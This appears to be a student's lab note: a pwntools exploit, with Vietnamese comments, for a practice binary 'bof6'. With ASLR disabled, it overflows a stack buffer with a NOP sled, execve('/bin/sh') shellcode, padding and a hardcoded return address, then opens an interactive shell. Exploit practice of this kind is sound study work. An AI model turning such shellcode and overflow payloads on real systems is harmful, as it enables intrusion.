```python
from pwn import *

elf=ELF('./bof6')

context.log_level='debug'

p=process('./bof6',env={}, aslr=False)

offset_ret = 520

nop_sled=asm('nop',arch='amd64')*200

#dia chi cua ret theo gdb dong

ret_adrr=0x00007fffffffecf8

buff_adrr=ret_adrr-520

shell_code=asm(

    '''

    mov rax, 0x3b

    mov rdi, 29400045130965551        

    push rdi

    mov rdi, rsp

    xor rsi,rsi

    xor rdx, rdx

    syscall    

    ''',arch='amd64')

payload=b""

payload+=nop_sled

payload+=shell_code

#padding

payload+=b'A'*(offset_ret-200-len(shell_code))

payload+=p64(buff_adrr+100) # nhay vao giua cua nop sled

##

input("nhap de tiep tuc")

p.sendlineafter(b'>', b'2')

p.sendafter(b'>', payload)

#

p.interactive()
```

> [!NOTE] note 
> Dung nopsled nhu bai 5
--> do  tat aslr nen ta co the truc tiep thao tac tren dia chi trong stack

![[Pasted image 20260520203622.png]]
